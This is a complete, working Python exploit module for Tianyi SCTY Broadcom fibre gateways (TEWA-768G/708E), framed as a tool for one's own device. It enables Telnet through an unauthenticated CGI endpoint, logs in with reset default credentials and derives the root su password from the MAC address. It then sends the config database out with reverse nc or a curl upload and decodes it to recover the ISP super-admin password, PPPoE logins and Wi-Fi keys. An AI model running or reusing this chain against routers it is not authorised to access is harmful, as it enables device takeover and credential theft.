# -*- coding: utf-8 -*-
"""天邑 SCTY 电信博通平台（TEWA-768G / 708E 等，ty_httpd + psi 配置库）。

来源：恩山 TEWA-768G 实测帖（tid=8500508）与作者附带的 C# 工具
`tewa_superpw_csharp` v1/v3 源码，以及 708E 社区实测差异。

流程（仅用于自有设备）：
  1. GET :8080/entelnet.cgi 免登录开 Telnet（会把 Telnet 账号重置为
     telnetadmin / telnetadmin；关闭接口 /distelnet.cgi）
  2. Telnet 单次登录（uid=100，非 root）
  3. 从 /sys/class/net/br0/address（回退 eth0）读 MAC
  4. 由 MAC 推导 3 个 su 候选，按 CT1→CT2→CT3 顺序试；失败必须等待
     （3 次错锁 60 秒，且与 Telnet 登录失败共用计数）
     注：公开参考实现（generate_a1.py）的候选表有 5 张，本实现只收录了前 3 张，
     命中第 4/5 张表的机型会在 su 阶段失败（不会盲猜）。
  5. 定位配置库 /data/psi（root-only）
  6. 导出并校验：PC 监听 + 设备 `nc <pc> <port> < /data/psi`（反向 nc，首选）
     或设备 curl --data-binary 上传（768G 实测有 curl）；比对 wc -c 与 md5sum
  7. 本地解 LZW（offset 60，MSB-first，9→16bit，early change），取
     DeviceInfo.X_CT-COM_TeleComAccount.Password（XML 实体需还原）
  8. 回 :8080 用 telecomadmin 登录并打开 super-only 页 MU_User_Management.html
     （>1000 字节且含 telecomadmin）。80 端口 LuCI 写死只认 useradmin，
     超管口令在 80 永远报密码错，不要在 80 上验证。

注意：部分省份固件的 psi 里没有 X_CT-COM_TeleComAccount/Password（超管口令
由云端下发），此时如实返回 no_telecom_password，不编造。
"""
import base64
import hashlib
import html
import re
import socket
import threading
import time
import urllib.parse
import uuid
from http.server import BaseHTTPRequestHandler, HTTPServer

from .core import Http, Telnet, decode_body, log

SU_TABLES = (
    "QbNUTaMecPWVSKdCgXIJRrsfYXwyqpvnDHWzQuPmAGtAxRTphBcwBnNkjbFmvVMq"
    "aFkEutSrDCxsCKjBzEyDEUJTZfHZghMHYFdeASGNaUgFtdbYRkshJHkFNXMcKdfw",
    "NXMcKdfwRkshJHkFaUgFtdbYYFdeASGNZfHZghMHzEyDEUJTDCxsCKjBaFkEutSr"
    "jbFmvVMqhBcwBnNkAGtAxRTpDHWzQuPmYXwyqpvngXIJRrsfcPWVSKdCQbNUTaMe",
    "eMaTUNbQCdKSVWPcfsrRJIXgnvpqywXYmPuQzWHDpTRxAtGAkNnBwcBhqMVvmFbj"
    "rStuEkFaBjKCsxCDTJUEDyEzHMhgZHfZNGSAedFYYbdtFgUaFkHJhskRwfdKcMXN",
)

PSI_PATH = "/data/psi"
TELNET_USER = "telnetadmin"
TELNET_PASS = "telnetadmin"
SUPER_USER = "telecomadmin"


# ─────────────────────────── SU 口令派生 ───────────────────────────
def su_candidates(mac):
    """由设备 MAC 返回 (CT1, CT2, CT3) 三个 SU 候选口令。

    CT1=天邑博通版（768G/708E 命中），CT2=天邑另一分支，CT3=特艺。
    """
    hex_clean = "".join(c for c in (mac or "").upper() if c in "0123456789ABCDEF")
    if len(hex_clean) < 12:
        return ()
    tail = hex_clean[-8:]
    v19 = [ord(c) for c in reversed(tail)]
    v10 = 5
    for j, v in enumerate(v19):
        if 49 <= v <= 57:
            v10 = (v - 48) | j
            break
    out = [[], [], []]
    for k in range(8):
        v15 = (v19[k] & v19[7 - k]) if k < 4 else (v19[k] | v19[k - 4])
        v16 = v15 + v10
        if v16 > 127:
            v10 = k
            v16 = k
        for i in range(3):
            out[i].append(SU_TABLES[i][v16])
        v10 += max(k, 1)
    return tuple("".join(x) for x in out)


# ─────────────────────────── psi / LZW ───────────────────────────
def lzw_decode(data, init_width=9, max_width=16, early=1, clear=256, eof=257):
    """psi 载荷的 LZW 解码：MSB-first，9→16 bit，early change。"""
    total_bits = len(data) * 8
    pos = 0

    def read_code(w):
        nonlocal pos
        if pos + w > total_bits:
            return None
        v = 0
        for i in range(w):
            bit = (data[(pos + i) >> 3] >> (7 - ((pos + i) & 7))) & 1
            v = (v << 1) | bit
        pos += w
        return v

    table = {i: bytes([i]) for i in range(256)}
    next_code, width, prev = 258, init_width, None
    out = bytearray()
    while True:
        code = read_code(width)
        if code is None or code == eof:
            break
        if code == clear:
            table = {i: bytes([i]) for i in range(256)}
            next_code, width, prev = 258, init_width, None
            continue
        if code in table:
            entry = table[code]
        elif prev is not None and code == next_code:
            entry = prev + prev[:1]
        else:
            raise ValueError("LZW 数据异常，非法码 %s (next=%s)" % (code, next_code))
        out += entry
        if prev is not None:
            table[next_code] = prev + entry[:1]
            next_code += 1
            if next_code + early >= (1 << width) and width < max_width:
                width += 1
        prev = entry
    return bytes(out)


def _decode_text(b):
    for enc in ("utf-8", "gb18030"):
        try:
            return b.decode(enc)
        except UnicodeDecodeError:
            continue
    return b.decode("utf-8", "replace")


def decode_psi(blob):
    """把 /data/psi 的原始字节解成 TR-098 XML 文本。"""
    if not blob:
        raise ValueError("psi 为空")
    if blob[:11] == b"<compressed":
        if len(blob) <= 60:
            raise ValueError("psi 太短")
        xml = lzw_decode(blob[60:])
        text = _decode_text(xml)
        if not text.lstrip().startswith("<?xml"):
            raise ValueError("LZW 解出来不是 XML（参数不对？）")
        return text
    idx = blob.find(b"<?xml")
    if idx >= 0:
        return _decode_text(blob[idx:])
    raise ValueError("不是可识别的 psi 容器")


def _xml_text(v):
    """XML 文本节点反转义（&#37; → %，&amp; → & 等）。"""
    return html.unescape(v or "").strip()


def _block(xml, name):
    m = re.search(r"<%s>(.*?)</%s>" % (re.escape(name), re.escape(name)), xml or "", re.S)
    return m.group(1) if m else ""


def _tag(block, name):
    m = re.search(r"<%s>(.*?)</%s>" % (re.escape(name), re.escape(name)), block or "", re.S)
    return _xml_text(m.group(1)) if m else ""


def _b64_text(raw):
    s = (raw or "").strip()
    if not s:
        return ""
    try:
        pad = "=" * (-len(s) % 4)
        return base64.b64decode(s + pad).decode("latin1").strip("\x00").strip()
    except Exception:
        return s


def parse_psi(xml):
    """从 psi XML 提取凭据。字段缺失一律返回空，不猜测。"""
    info = {
        "mac": _tag(xml, "X_CT-COM_MACAddress"),
        "super_user": SUPER_USER,
        "super_password": "",
        "telnet_user": "", "telnet_password": "",
        "ftp_user": "", "ftp_password": "",
        "local_login": "",
        "pppoe": [], "wifi": [], "acs_url": "",
    }
    acc = _block(xml, "X_CT-COM_TeleComAccount")
    if acc:
        info["super_password"] = _tag(acc, "Password")
    sm = _block(xml, "X_CT-COM_ServiceManage")
    if sm:
        info["telnet_user"] = _tag(sm, "TelnetUserName")
        info["telnet_password"] = _tag(sm, "TelnetPassword")
        info["ftp_user"] = _tag(sm, "FtpUserName")
        info["ftp_password"] = _tag(sm, "FtpPassword")
    lc = _block(xml, "X_BROADCOM_COM_LoginCfg")
    if lc:
        info["local_login"] = _b64_text(_tag(lc, "UserPassword"))

    seen = set()
    conn_re = re.compile(r"<WAN(?:PPP|IP)Connection>(.*?)</WAN(?:PPP|IP)Connection>", re.S)
    for m in conn_re.finditer(xml or ""):
        blk = m.group(1)
        user = _tag(blk, "Username")
        if not user:
            continue
        pw_raw = _tag(blk, "Password")
        pw = _b64_text(pw_raw) if pw_raw else ""
        ct = _tag(blk, "ConnectionType")
        key = (user, pw, ct)
        if key not in seen:
            seen.add(key)
            info["pppoe"].append({"user": user, "password": pw, "connection_type": ct})
    if not info["pppoe"]:
        # 兜底：有些固件不按标准块嵌套，只在 <Name>…VID…</Name> 之后列字段
        for m in re.finditer(r"<Name>([^<]*VID[^<]*)</Name>", xml or ""):
            seg = (xml or "")[m.end():m.end() + 900]
            user = _tag(seg, "Username")
            if not user:
                continue
            pw_raw = _tag(seg, "Password")
            pw = _b64_text(pw_raw) if pw_raw else ""
            ct = _tag(seg, "ConnectionType")
            key = (user, pw, ct)
            if key not in seen:
                seen.add(key)
                info["pppoe"].append({"user": user, "password": pw, "connection_type": ct})

    for m in re.finditer(r"<PreSharedKey>(.*?)</PreSharedKey>", xml or "", re.S):
        k = _xml_text(m.group(1))
        if k:
            info["wifi"].append(k)

    ms = _block(xml, "ManagementServer")
    if ms:
        info["acs_url"] = _tag(ms, "URL")
    return info


# ─────────────────────────── 8080 Web ───────────────────────────
def build_get_login_path(user, password):
    """768G 系 GET 登录 URL（% / # 等必须百分号编码，否则 400）。"""
    return "/login.cgi?username=%s&psd=%s" % (
        urllib.parse.quote(user, safe=""),
        urllib.parse.quote(password, safe=""),
    )


class SctyWeb:
    def __init__(self, host, port=8080, timeout=8.0, http=None):
        self.host, self.port = host, port
        self.base = "http://%s:%d" % (host, port)
        self.http = http or Http(self.base, timeout)

    # -- Telnet 开关（免登录） --
    def enable_telnet(self):
        try:
            body, st = self.http.get("/entelnet.cgi", raw=True)
        except Exception as e:
            log("WARN", "entelnet.cgi 请求失败：%s" % e)
            return False
        return b"SUCCESS" in (body or b"").upper()

    def disable_telnet(self):
        try:
            body, st = self.http.get("/distelnet.cgi", raw=True)
        except Exception as e:
            log("WARN", "distelnet.cgi 请求失败：%s" % e)
            return False
        if st != 200:
            log("WARN", "distelnet.cgi 返回 HTTP %s" % st)
            return False
        up = (body or b"").upper()
        if up and b"SUCCESS" not in up and b"OK" not in up:
            log("WARN", "distelnet.cgi 响应异常：%r" % (body or b"")[:80])
            return False
        return True

    # -- 登录：768G 是 GET ?psd=；708E 是 POST username/password/save= --
    def login_get(self, user, password):
        try:
            body, st = self.http.get(build_get_login_path(user, password))
        except Exception:
            return False
        if st != 200:
            return False
        return "main.html" in (body or "")

    def login_post(self, user, password):
        try:
            body, st = self.http.post_form(
                "/login.cgi",
                {"username": user, "password": password, "save": ""})
        except Exception:
            return False
        low = (body or "").lower()
        return st == 200 and ("logout" in low or "welcome" in low)

    def is_super(self):
        """超管独占页：>1000 字节且含 telecomadmin（普通会话被弹回登录页）。"""
        try:
            body, st = self.http.get("/MU_User_Management.html", raw=True)
        except Exception:
            return False
        return st == 200 and len(body or b"") > 1000 and b"telecomadmin" in (body or b"").lower()

    def verify_super(self, password):
        """依次尝试 GET / POST 登录 telecomadmin，并用超管独占页验收。

        返回命中方式 "get"/"post"；都失败返回 None。
        """
        if not password:
            return None
        for mode, fn in (("get", self.login_get), ("post", self.login_post)):
            if fn(SUPER_USER, password) and self.is_super():
                return mode
        return None


def probe_http(host, port=8080, timeout=5.0):
    """只读探测：该端口首页是否天邑 SCTY ty_httpd 特征。"""
    base = "http://%s:%d" % (host, port)
    h = Http(base, timeout)
    try:
        body, st = h.get("/")
    except Exception:
        return False
    if st != 200:
        return False
    low = (body or "").lower()
    if "cgi-bin/luci" in low or "luci-static" in low:
        return False
    markers = ("login.cgi", "md_device_user", "ty_httpd", "scty")
    if any(k in low for k in markers):
        return True
    # 电信天翼网关标题 + 该端口上没有 LuCI 字样（80 才是 LuCI）
    if "中国电信智能网关" in (body or "") and "luci" not in low:
        return True
    return False


# ─────────────────────────── Telnet 辅助 ───────────────────────────
def _tcp_open(host, port, timeout=2.0):
    try:
        with socket.create_connection((host, port), timeout=timeout):
            return True
    except OSError:
        return False


def _wait_telnet_closed(host, port, timeout=2.0, attempts=5, delay=0.8):
    """等 Telnet 端口真正关掉；返回 True 表示已确认关闭。"""
    for _ in range(attempts):
        if not _tcp_open(host, port, timeout):
            return True
        time.sleep(delay)
    return False


def _wait_any(tn, tokens, timeout):
    """等待任一 token 出现，按缓冲区最早出现位置返回 (token, idx, 剩余)。"""
    end = time.time() + timeout
    toks = [t.lower() for t in tokens]
    while True:
        low = tn.buf.lower()
        best = None
        for t in toks:
            i = low.find(t)
            if i >= 0 and (best is None or i < best[1]):
                best = (t, i)
        if best is not None:
            return best
        if time.time() >= end:
            return None
        try:
            tn._recv(0.2)
        except Exception:
            return None


def _cmd(tn, cmd, timeout=8.0):
    """在已登录 shell 里执行命令并返回输出（随机边界，避免回显/固定 marker 污染）。"""
    tag = uuid.uuid4().hex[:10]
    start, end = "SCTY_S_" + tag, "SCTY_E_" + tag
    tn.buf = ""
    tn.send("M=%s; echo SCTY_S_$M; %s; echo SCTY_E_$M" % (tag, cmd))
    got = _wait_any(tn, [end], timeout)
    if got is None:
        return None
    buf = tn.buf
    i_end = buf.rfind(end)
    i_start = buf.rfind(start, 0, i_end)
    if i_start < 0:
        return ""
    out = buf[i_start + len(start):i_end]
    out = out.replace("\r", "")
    lines = [ln for ln in out.split("\n")]
    while lines and not lines[0].strip():
        lines.pop(0)
    while lines and not lines[-1].strip():
        lines.pop()
    return "\n".join(lines).strip()


def _telnet_login_once(host, port, timeout):
    """单次 telnetadmin 登录（不做多口令轮试，避免触发锁定计数）。"""
    try:
        tn = Telnet(host, port, timeout=timeout)
    except Exception as e:
        log("WARN", "Telnet 连接失败：%s" % e)
        return None
    try:
        r = _wait_any(tn, ["login:", "login："], timeout)
        if not r:
            tn.close()
            return None
        tn.buf = ""
        tn.send(TELNET_USER)
        r = _wait_any(tn, ["assword:", "assword：", "incorrect", "login:", "Login:"], timeout)
        if not r or not r[0].startswith("assword"):
            tn.close()
            return None
        tn.buf = ""
        tn.send(TELNET_PASS)
        r = _wait_any(tn, ["$", "#", "incorrect", "login:", "Login:", "denied", "failed"], timeout)
        if not r or r[0] not in ("$", "#"):
            tn.close()
            return None
        time.sleep(0.15)
        return tn
    except Exception as e:
        log("WARN", "Telnet 登录异常：%s" % e)
        try:
            tn.close()
        except Exception:
            pass
        return None


def _connect_telnet(host, port, timeout, tries=3, delay=1.0):
    for i in range(tries):
        tn = _telnet_login_once(host, port, timeout)
        if tn is not None:
            return tn
        if i + 1 < tries:
            log("INFO", "Telnet 暂未就绪，%.1fs 后重试（%d/%d）" % (delay, i + 2, tries))
            time.sleep(delay)
    return None


def _su_attempt(tn, password, timeout):
    """尝试一次 su；成功返回 True（并用 id -u 复核 uid=0）。"""
    tn.buf = ""
    tn.send("su")
    r = _wait_any(tn, ["assword:", "assword：", "incorrect", "not found"], timeout)
    if not r or not r[0].startswith("assword"):
        return False
    tn.buf = ""
    tn.send(password)
    r = _wait_any(tn, ["#", "error", "incorrect", "failed", "assword:"], timeout)
    if not r or r[0] != "#":
        return False
    uid = _cmd(tn, "id -u", timeout=3)
    return (uid or "").strip() == "0"


# ─────────────────────────── 导出 psi ───────────────────────────
def _local_ip_for(host):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect((host, 9))
        return s.getsockname()[0]
    except Exception:
        return None
    finally:
        s.close()


class _TcpSink(threading.Thread):
    def __init__(self, bind_ip, port, timeout=25.0):
        super().__init__(daemon=True)
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.bind((bind_ip or "0.0.0.0", port))
        self.sock.listen(1)
        self.sock.settimeout(timeout)
        self.data = None
        self.error = None

    def run(self):
        try:
            conn, _ = self.sock.accept()
            conn.settimeout(2.0)
            buf = bytearray()
            while True:
                try:
                    chunk = conn.recv(65536)
                except socket.timeout:
                    break
                if not chunk:
                    break
                buf += chunk
            conn.close()
            self.data = bytes(buf)
        except Exception as e:
            self.error = e
        finally:
            try:
                self.sock.close()
            except Exception:
                pass


class _PostSink:
    def __init__(self):
        self.data = None


def _http_sink(bind_ip, port, timeout=25.0):
    sink = _PostSink()

    class Handler(BaseHTTPRequestHandler):
        def do_POST(self):
            try:
                n = int(self.headers.get("Content-Length") or 0)
                sink.data = self.rfile.read(n) if n > 0 else b""
                self.send_response(200)
                self.send_header("Content-Length", "2")
                self.end_headers()
                self.wfile.write(b"OK")
            except Exception:
                try:
                    self.send_response(500)
                    self.end_headers()
                except Exception:
                    pass

        def log_message(self, format, *args):  # noqa: A002 - match BaseHTTPRequestHandler signature
            pass

    srv = HTTPServer((bind_ip or "", port), Handler)
    srv.timeout = timeout

    def serve():
        try:
            for _ in range(2):
                srv.handle_request()
                if sink.data is not None:
                    break
        finally:
            srv.server_close()

    t = threading.Thread(target=serve, daemon=True)
    t.start()
    return sink, srv, t


def _device_digest(tn, path, timeout):
    size = None
    md5 = None
    out = _cmd(tn, "wc -c %s 2>/dev/null" % path, timeout=timeout)
    m = re.search(r"(\d+)\s+\S*psi", out or "")
    if m:
        size = int(m.group(1))
    out = _cmd(tn, "md5sum %s 2>/dev/null" % path, timeout=timeout)
    m = re.search(r"([0-9a-fA-F]{32})", out or "")
    if m:
        md5 = m.group(1).lower()
    return size, md5


def _try_nc(tn, host, path, pc_ip, port, timeout, logf):
    sink = _TcpSink("0.0.0.0", port, timeout=timeout + 15)
    sink.start()
    out = _cmd(tn, "nc %s %d < %s" % (pc_ip, port, path), timeout=timeout + 5)
    if out is None:
        logf("WARN", "设备执行 nc 超时")
    sink.join(timeout + 18)
    if sink.data is None and sink.error:
        logf("WARN", "反向 nc 失败：%s" % sink.error)
    return sink.data


def _try_curl(tn, host, path, pc_ip, port, timeout, logf):
    # 检查设备是否有 curl
    has = _cmd(tn, "command -v curl", timeout=timeout)
    if not has:
        logf("WARN", "设备无 curl")
        return None
    sink, srv, t = _http_sink("0.0.0.0", port, timeout=timeout + 10)
    out = _cmd(tn, "curl -s --data-binary @%s http://%s:%d/psi.lzw -o /dev/null" % (path, pc_ip, port),
               timeout=timeout + 10)
    t.join(timeout + 12)
    try:
        srv.server_close()
    except Exception:
        pass
    if out is None:
        logf("WARN", "设备 curl 上传超时")
    return sink.data


def _export_psi(tn, host, path, pc_ip, listen_port, methods, timeout, logf):
    """按顺序尝试导出；每次现取大小与 MD5 校验，绝不写死。"""
    for method in methods:
        for attempt in range(2):
            size, md5 = _device_digest(tn, path, timeout)
            logf("INFO", "导出方式 %s（第 %d 次）：设备侧 %s 字节，MD5 %s"
                 % (method, attempt + 1, size if size is not None else "?", md5 or "?"))
            if method == "nc":
                data = _try_nc(tn, host, path, pc_ip, listen_port, timeout, logf)
            else:
                data = _try_curl(tn, host, path, pc_ip, listen_port, timeout, logf)
            if data is None:
                continue
            got_md5 = hashlib.md5(data).hexdigest()
            logf("DATA", "收到 %d 字节，MD5 %s" % (len(data), got_md5))
            if size is not None and len(data) != size:
                logf("WARN", "字节数不一致（设备 %d，收到 %d）" % (size, len(data)))
                continue
            if md5 and got_md5 != md5:
                logf("WARN", "MD5 不一致（设备 %s，收到 %s）" % (md5, got_md5))
                continue
            return data, method, size, md5
    return None, None, None, None


# ─────────────────────────── 主流程 ───────────────────────────
def extract(host, http_port=8080, telnet_port=23, export_method="auto",
            pc_ip="", listen_port=9001, su_wait=60.0, keep_telnet=False,
            verify=True, timeout=8.0, log=None):
    """取出 TEWA-768G 等 SCTY 博通光猫的超管口令。

    返回 dict：ok / reason / verified / verify_method / super_password /
    su_password / mac / ...（解析出的其他凭据）。凭据字段敏感，不要外传。
    """
    logf = log or globals()["log"]
    res = {
        "ok": False, "reason": "", "host": host, "http_port": http_port,
        "super_user": SUPER_USER, "super_password": "",
        "verified": False, "verify_method": None,
    }
    web = SctyWeb(host, port=http_port, timeout=timeout)
    tn = None
    telnet_enabled = False
    su_password = None

    def fail(reason):
        res["reason"] = reason
        logf("WARN", "失败：%s" % reason)
        return res

    try:
        # [0/7] 先确认 8080 可达
        try:
            with socket.create_connection((host, http_port), timeout=timeout):
                pass
        except OSError as e:
            logf("WARN", "%s:%d 不可达：%s" % (host, http_port, e))
            return fail("http_unreachable")

        # [1/7] 开 Telnet
        logf("INFO", "[1/7] 开启 Telnet（/entelnet.cgi）")
        if not web.enable_telnet():
            return fail("entelnet_failed")
        telnet_enabled = True
        logf("DATA", "status=SUCCESS（Telnet 账号已重置为 %s/%s）" % (TELNET_USER, TELNET_PASS))
        time.sleep(1.0)

        # [2/7] Telnet 单次登录
        logf("INFO", "[2/7] Telnet 登录（单次尝试）")
        tn = _connect_telnet(host, telnet_port, timeout)
        if tn is None:
            return fail("telnet_login_failed")
        logf("DATA", "Telnet 登录成功（非 root）")

        # [3/7] MAC
        logf("INFO", "[3/7] 读取设备 MAC")
        mac = ""
        for p in ("/sys/class/net/br0/address", "/sys/class/net/eth0/address"):
            out = _cmd(tn, "cat %s 2>/dev/null" % p, timeout=timeout)
            m = re.search(r"([0-9a-fA-F]{2}:){5}[0-9a-fA-F]{2}", out or "")
            if m:
                mac = m.group(0).lower()
                break
        if not mac:
            return fail("mac_not_found")
        res["mac"] = mac
        logf("DATA", "MAC = %s" % mac)

        # [4/7] su 提权
        logf("INFO", "[4/7] su 提权（MAC 派生候选，3 次错锁 60 秒，与 Telnet 登录共用计数）")
        cands = su_candidates(mac)
        if not cands:
            return fail("su_candidates_empty")
        hit = None
        for idx, cand in enumerate(cands):
            if idx > 0:
                logf("WARN", "上一候选失败，按锁定窗口等待 %.0fs 后再试 CT%d" % (su_wait, idx + 1))
                time.sleep(max(0.0, su_wait))
                tn = _connect_telnet(host, telnet_port, timeout)
                if tn is None:
                    return fail("telnet_relogin_failed")
            ok = _su_attempt(tn, cand, timeout)
            if ok:
                hit = cand
                logf("DATA", "SU 命中：CT%d" % (idx + 1))
                break
            logf("WARN", "SU 候选 CT%d 失败" % (idx + 1))
            if tn is not None:
                try:
                    tn.close()
                except Exception:
                    pass
            tn = None
        if hit is None:
            return fail("su_failed")
        su_password = hit
        res["su_password"] = hit

        # [5/7] 配置库
        logf("INFO", "[5/7] 定位配置库 %s" % PSI_PATH)
        out = _cmd(tn, "ls -l %s 2>/dev/null" % PSI_PATH, timeout=timeout)
        if not out or PSI_PATH not in out:
            return fail("psi_missing")
        logf("DATA", "%s 可读" % PSI_PATH)

        # [6/7] 导出 psi
        logf("INFO", "[6/7] 导出 psi（反向 nc / curl 上传，含大小与 MD5 校验）")
        pc_ip = (pc_ip or "").strip() or (_local_ip_for(host) or "")
        if not pc_ip:
            return fail("pc_ip_unknown")
        logf("DATA", "本机监听地址 %s:%d" % (pc_ip, listen_port))
        if export_method == "auto":
            methods = ["nc", "curl"]
        else:
            methods = [export_method]
        blob, used, dev_size, dev_md5 = _export_psi(
            tn, host, PSI_PATH, pc_ip, listen_port, methods, timeout, logf)
        if blob is None:
            return fail("export_failed")
        res["export_method"] = used
        res["psi_bytes"] = len(blob)
        res["psi_md5"] = hashlib.md5(blob).hexdigest()
        logf("DATA", "导出成功：%d 字节（方式 %s）" % (len(blob), used))

        # [7/7] 解 LZW + 解析 + 验证
        logf("INFO", "[7/7] 解 LZW 并解析超管口令")
        try:
            xml = decode_psi(blob)
        except Exception as e:
            logf("WARN", "LZW 解码失败：%s" % e)
            return fail("decode_failed")
        res["xml_chars"] = len(xml)
        logf("DATA", "XML %d 字符，解码校验通过" % len(xml))
        info = parse_psi(xml)
        for k, v in info.items():
            if k == "super_user":
                continue
            if k == "mac" and not v:
                continue
            res[k] = v
        res["super_user"] = SUPER_USER
        pw = info.get("super_password") or ""
        if not pw:
            logf("WARN", "psi 中没有 X_CT-COM_TeleComAccount/Password（可能云端下发）")
            return fail("no_telecom_password")
        res["super_password"] = pw
        logf("DATA", "telecomadmin 口令：%s" % pw)

        if verify:
            logf("INFO", "验证：用超管账号登 8080 并打开 MU_User_Management.html")
            mode = web.verify_super(pw)
            res["verify_method"] = mode
            res["verified"] = bool(mode)
            if not mode:
                return fail("super_verify_failed")
            logf("DATA", "验证通过（%s 登录，超管独占页可访问）" % mode.upper())
            res["ok"] = True
            res["reason"] = ""
        else:
            res["verified"] = None
            res["ok"] = True
            res["reason"] = ""
        return res

    except Exception as e:
        logf("WARN", "异常：%s: %s" % (e.__class__.__name__, e))
        res["reason"] = "exception: %s" % e
        return res
    finally:
        if tn is not None:
            try:
                tn.close()
            except Exception:
                pass
        if telnet_enabled and not keep_telnet:
            api_ok = web.disable_telnet()
            closed = _wait_telnet_closed(host, telnet_port, timeout=min(2.0, timeout))
            if closed and api_ok:
                logf("INFO", "收尾：已调用 /distelnet.cgi 并确认 Telnet 端口关闭")
            elif closed:
                logf("WARN", "收尾：/distelnet.cgi 调用失败，但 Telnet 端口已确认关闭")
            elif api_ok:
                logf("WARN", "收尾：/distelnet.cgi 返回成功，但 Telnet 端口仍开放，请手动确认")
            else:
                logf("WARN", "收尾：关闭 Telnet 失败且端口仍开放，请手动确认 Telnet 状态")
